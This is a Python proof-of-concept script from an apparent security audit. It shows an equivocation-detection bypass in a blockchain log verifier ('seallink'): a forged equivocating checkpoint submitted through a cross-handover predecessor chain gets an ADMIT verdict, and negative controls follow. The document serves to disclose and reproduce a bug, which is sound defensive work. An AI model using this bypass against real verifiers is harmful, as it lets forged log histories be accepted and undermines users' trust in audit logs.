#!/usr/bin/env python3
"""PoC 02 (BLOCKER): Cross-handover jump-reorg equivocation bypass when is_head=False.

Target: tools/seallink_verifier.py:7618-7628, 8168-8271
Ref:    SPEC-05 §6 / R17-1 B-04 (incomplete closure)

Demonstrates that draft.18 moved `seq == max_seq` and `not ex_head_orphaned and seq == max_seq + 1`
out of `if is_head:`, BUT left the reorg-jump equivocation branch
(`if ex_head_orphaned and p["seq"] > ex_head["max_seq"]:`, L8209-8271) trapped inside
`if journal is not None and is_head:`!

Attack:
  1. Honest verifier persists L_0 at seq=2 (SID_2_A, block_hash=B_old) in FencedJournal.
  2. Malicious operator reorgs B_old (ex_head_orphaned=True), mines equivocating
     L_0 seq=2 (SID_2_B != SID_2_A, rewriting denials_root/batch_root), immediately mines
     L_0 seq=3 (terminal=True, handover_next_policy), and mines L_1 seq=1
     (predecessor_log_id=L_0).
  3. Attacker submits L_1 seq=1 with predecessor_chain=[L_0 seq=3] to
     verify_log_checkpoint(..., journal=j, is_head=True).
  4. _authenticate_predecessor_chain verifies L_0 seq=3 with is_head=False (L7623).
     Because `is_head=False`, L8209-8271 is NEVER executed!
  5. Result: verify_log_checkpoint returns ADMIT and persists L_1 with ZERO LOG_COMPROMISED!

Exit code 0 iff exploit AND negative controls reproduce cleanly.
"""

from __future__ import annotations

import copy
import sys

from _audit_helpers import MAIN_GENESIS, add_name, add_tx, clean_ch, h32, kp, make_chain, make_verifier, sl, sv, w_input


def main() -> int:
    ch_a = make_chain(tip_h=750500)
    k_o, k_n, k_s = kp("log-own"), kp("log-notary"), kp("log-seal")
    l_reg = {"txid": h32("notary-fu"), "vout": 0}
    l_pin = {"name": "id/notary", "owner_policy": k_o["owner_pol"], "registration": l_reg}
    add_name(ch_a, "id/notary", l_reg, k_o["owner_pol"], {"link": {"notary": k_n["xonly"]}}, first_h=748000, upd_h=748100)

    gen_tx = h32("l0-gen")
    gen_op = {"txid": gen_tx, "vout": 0}
    add_tx(ch_a, gen_tx, 749000, {"0": {"script_pubkey_hex": k_s["p2wpkh_spk"], "value_sat": 1000}})
    lid0 = sl.compute_log_id("main", MAIN_GENESIS, "notary", "id/notary", l_reg, gen_op)

    # L_0 seq=1 (common ancestor)
    cp1_p = {
        "batch_count": 0,
        "batch_root": sl.EMPTY_BATCH_ROOT,
        "checkpoints_root": sl.EMPTY_CHECKPOINTS_ROOT,
        "cumulative_entries_count": 0,
        "denials_root": sl.SMT_EMPTY_ROOT,
        "genesis": MAIN_GENESIS,
        "genesis_seal_outpoint": gen_op,
        "issuer": l_pin,
        "log_id": lid0,
        "network": "main",
        "next_log_policy": k_s["owner_pol"],
        "next_log_vout": 1,
        "prev_log_outpoint": gen_op,
        "role": "notary",
        "seq": 1,
        "terminal": False,
        "type": "seallink-log-checkpoint/1",
    }
    cp1_env = sl.sign_envelope(cp1_p, [k_n["sk"]])
    cp1_sid = sl.checkpoint_state_id(cp1_p)
    cp1_tx = h32("l0-cp1-tx")
    ch_a["txs"][gen_tx]["outputs"]["0"]["spent_by_txid"] = cp1_tx
    add_tx(
        ch_a,
        cp1_tx,
        749010,
        {"1": {"script_pubkey_hex": k_s["p2wpkh_spk"], "value_sat": 1000}},
        inputs=[w_input(ch_a, gen_tx, 0, key_info=k_s)],
        opreturn_hex=sl.encode_opreturn(0x14, sl.content_addr(cp1_env)).hex(),
    )

    # Fork A (initially seen & persisted by verifier): L_0 seq=2 with batch_count=1 (SID_2_A)
    ch_b_base = copy.deepcopy(ch_a)
    leaf_a = sl.log_entry_digest(0x01, h32("entry-A"))
    broot_a, _ = sl.build_merkle_tree([leaf_a])
    c2_root = sl.rfc9162_mth([sl.ckpt_leaf(1, cp1_sid)]).hex()
    cp2a_p = {
        "batch_count": 1,
        "batch_root": broot_a,
        "checkpoints_root": c2_root,
        "cumulative_entries_count": 1,
        "denials_root": sl.SMT_EMPTY_ROOT,
        "genesis": MAIN_GENESIS,
        "genesis_seal_outpoint": gen_op,
        "issuer": l_pin,
        "log_id": lid0,
        "network": "main",
        "next_log_policy": k_s["owner_pol"],
        "next_log_vout": 1,
        "prev_checkpoint_id": cp1_sid,
        "prev_log_outpoint": {"txid": cp1_tx, "vout": 1},
        "role": "notary",
        "seq": 2,
        "terminal": False,
        "type": "seallink-log-checkpoint/1",
    }
    cp2a_env = sl.sign_envelope(cp2a_p, [k_n["sk"]])
    cp2a_sid = sl.checkpoint_state_id(cp2a_p)
    cp2a_tx = h32("l0-cp2a-tx")
    ch_a["txs"][cp1_tx]["outputs"]["1"]["spent_by_txid"] = cp2a_tx
    add_tx(
        ch_a,
        cp2a_tx,
        749020,
        {"1": {"script_pubkey_hex": k_s["p2wpkh_spk"], "value_sat": 1000}},
        inputs=[w_input(ch_a, cp1_tx, 1, key_info=k_s)],
        opreturn_hex=sl.encode_opreturn(0x14, sl.content_addr(cp2a_env)).hex(),
    )

    v = make_verifier()
    j = sv.FencedJournal(h32("j-b04"), chain_scope=("main", MAIN_GENESIS))
    r1 = v.verify_log_checkpoint(cp1_env, cp1_tx, clean_ch(ch_b_base), journal=j)
    r2 = v.verify_log_checkpoint(cp2a_env, cp2a_tx, clean_ch(ch_a), journal=j)
    assert r1.verdict == "ADMIT" and r2.verdict == "ADMIT", (r1, r2)

    # Simulate reorg of block containing cp2a_tx: mark journal's persisted block_hash orphaned
    j.log_heads[lid0]["block_hash"] = h32("orphaned-block-at-749020")

    # Fork B (equivocating branch): L_0 seq=2 (SID_2_B != SID_2_A) -> L_0 seq=3 (terminal handover) -> L_1 seq=1
    ch_b = copy.deepcopy(ch_b_base)
    leaf_b = sl.log_entry_digest(0x01, h32("EQUIVOCATING-entry-B"))
    broot_b, _ = sl.build_merkle_tree([leaf_b])
    cp2b_p = {**cp2a_p, "batch_root": broot_b}
    cp2b_env = sl.sign_envelope(cp2b_p, [k_n["sk"]])
    cp2b_sid = sl.checkpoint_state_id(cp2b_p)
    assert cp2b_sid != cp2a_sid
    cp2b_tx = h32("l0-cp2b-tx")
    ch_b["txs"][cp1_tx]["outputs"]["1"]["spent_by_txid"] = cp2b_tx
    add_tx(
        ch_b,
        cp2b_tx,
        749021,
        {"1": {"script_pubkey_hex": k_s["p2wpkh_spk"], "value_sat": 1000}},
        inputs=[w_input(ch_b, cp1_tx, 1, key_info=k_s)],
        opreturn_hex=sl.encode_opreturn(0x14, sl.content_addr(cp2b_env)).hex(),
    )

    # L_0 seq=3 (terminal handover)
    c3_leaves = [sl.ckpt_leaf(1, cp1_sid), sl.ckpt_leaf(2, cp2b_sid)]
    c3_root = sl.rfc9162_mth(c3_leaves).hex()
    cp3b_p = {
        "batch_count": 0,
        "batch_root": sl.EMPTY_BATCH_ROOT,
        "checkpoints_root": c3_root,
        "cumulative_entries_count": 1,
        "denials_root": sl.SMT_EMPTY_ROOT,
        "genesis": MAIN_GENESIS,
        "genesis_seal_outpoint": gen_op,
        "handover_next_policy": k_s["owner_pol"],
        "handover_next_vout": 1,
        "issuer": l_pin,
        "log_id": lid0,
        "network": "main",
        "prev_checkpoint_id": cp2b_sid,
        "prev_log_outpoint": {"txid": cp2b_tx, "vout": 1},
        "role": "notary",
        "seq": 3,
        "terminal": True,
        "type": "seallink-log-checkpoint/1",
    }
    cp3b_env = sl.sign_envelope(cp3b_p, [k_n["sk"]])
    cp3b_tx = h32("l0-cp3b-tx")
    ch_b["txs"][cp2b_tx]["outputs"]["1"]["spent_by_txid"] = cp3b_tx
    add_tx(
        ch_b,
        cp3b_tx,
        749030,
        {"1": {"script_pubkey_hex": k_s["p2wpkh_spk"], "value_sat": 1000}},
        inputs=[w_input(ch_b, cp2b_tx, 1, key_info=k_s)],
        opreturn_hex=sl.encode_opreturn(0x14, sl.content_addr(cp3b_env)).hex(),
    )
    ch_b_pre_l1 = copy.deepcopy(ch_b)

    # L_1 seq=1 handing over from equivocating L_0 seq=3
    l1_gen_op = {"txid": cp3b_tx, "vout": 1}
    lid1 = sl.compute_log_id(
        "main",
        MAIN_GENESIS,
        "notary",
        "id/notary",
        l_reg,
        l1_gen_op,
        predecessor_log_id=lid0,
        predecessor_terminal_denials_root=sl.SMT_EMPTY_ROOT,
    )
    l1_cp1_p = {
        "batch_count": 0,
        "batch_root": sl.EMPTY_BATCH_ROOT,
        "checkpoints_root": sl.EMPTY_CHECKPOINTS_ROOT,
        "cumulative_entries_count": 0,
        "denials_root": sl.SMT_EMPTY_ROOT,
        "genesis": MAIN_GENESIS,
        "genesis_seal_outpoint": l1_gen_op,
        "issuer": l_pin,
        "log_id": lid1,
        "network": "main",
        "next_log_policy": k_s["owner_pol"],
        "next_log_vout": 1,
        "predecessor_log_id": lid0,
        "predecessor_terminal_denials_root": sl.SMT_EMPTY_ROOT,
        "prev_log_outpoint": l1_gen_op,
        "role": "notary",
        "seq": 1,
        "terminal": False,
        "type": "seallink-log-checkpoint/1",
    }
    l1_cp1_env = sl.sign_envelope(l1_cp1_p, [k_n["sk"]])
    l1_cp1_tx = h32("l1-cp1-tx")
    ch_b["txs"][cp3b_tx]["outputs"]["1"]["spent_by_txid"] = l1_cp1_tx
    add_tx(
        ch_b,
        l1_cp1_tx,
        749040,
        {"1": {"script_pubkey_hex": k_s["p2wpkh_spk"], "value_sat": 1000}},
        inputs=[w_input(ch_b, cp3b_tx, 1, key_info=k_s)],
        opreturn_hex=sl.encode_opreturn(0x14, sl.content_addr(l1_cp1_env)).hex(),
    )

    # --- POSITIVE CONTROL (EXPLOIT): Present L_1 seq=1 with predecessor_chain=[L_0 seq=3] ---
    j_attack = copy.deepcopy(j)
    res_attack = v.verify_log_checkpoint(
        l1_cp1_env,
        l1_cp1_tx,
        clean_ch(ch_b),
        journal=j_attack,
        is_head=True,
        predecessor_chain=[{"checkpoint": cp3b_env, "checkpoint_txid": cp3b_tx}],
    )
    closure_after_attack = j_attack.lookup_closure({"log_id": lid0, "role": "notary", "subject_kind": "log"})
    print(f"[POS] Cross-handover jump-reorg equivocation (L_1 with pred=[L_0 seq=3]): verdict={res_attack.verdict}, refusal={res_attack.refusal_code}, L_0_closure={closure_after_attack}")
    assert res_attack.verdict == "ADMIT", res_attack
    assert closure_after_attack is None, closure_after_attack
    assert lid1 in j_attack.log_heads, "L_1 was persisted despite L_0 equivocation!"

    # --- NEGATIVE CONTROLS (direct L_0 seq=3 with is_head=True IS caught!) ---
    j_neg1 = copy.deepcopy(j)
    res_neg1 = v.verify_log_checkpoint(cp3b_env, cp3b_tx, clean_ch(ch_b_pre_l1), journal=j_neg1, is_head=True)
    print(f"[NEG-1] Direct L_0 seq=3 (is_head=True, no reorg proof): verdict={res_neg1.verdict}, refusal={res_neg1.refusal_code}")
    assert res_neg1.verdict == "REFUSE" and res_neg1.refusal_code == "CHAIN_FRAME_INVALID", res_neg1

    j_neg2 = copy.deepcopy(j)
    pf_c2b = sl.rfc9162_inclusion_proof(c3_leaves, 1)
    res_neg2 = v.verify_log_checkpoint(
        cp3b_env,
        cp3b_tx,
        clean_ch(ch_b_pre_l1),
        journal=j_neg2,
        is_head=True,
        reorg_prev_checkpoint=cp2b_env,
        reorg_prev_checkpoint_txid=cp2b_tx,
        reorg_prev_checkpoints_proof=pf_c2b,
    )
    closure_neg2 = j_neg2.lookup_closure({"log_id": lid0, "role": "notary", "subject_kind": "log"})
    print(f"[NEG-2] Direct L_0 seq=3 (is_head=True, with reorg proof of SID_2_B): verdict={res_neg2.verdict}, refusal={res_neg2.refusal_code}, L_0_closure_written={closure_neg2 is not None}")
    assert res_neg2.verdict == "REFUSE" and res_neg2.refusal_code == "LOG_COMPROMISED", res_neg2
    assert closure_neg2 is not None

    print("SUCCESS: PoC 02 reproduced cross-handover jump-reorg equivocation bypass on draft.18.")
    return 0


if __name__ == "__main__":
    sys.exit(main())
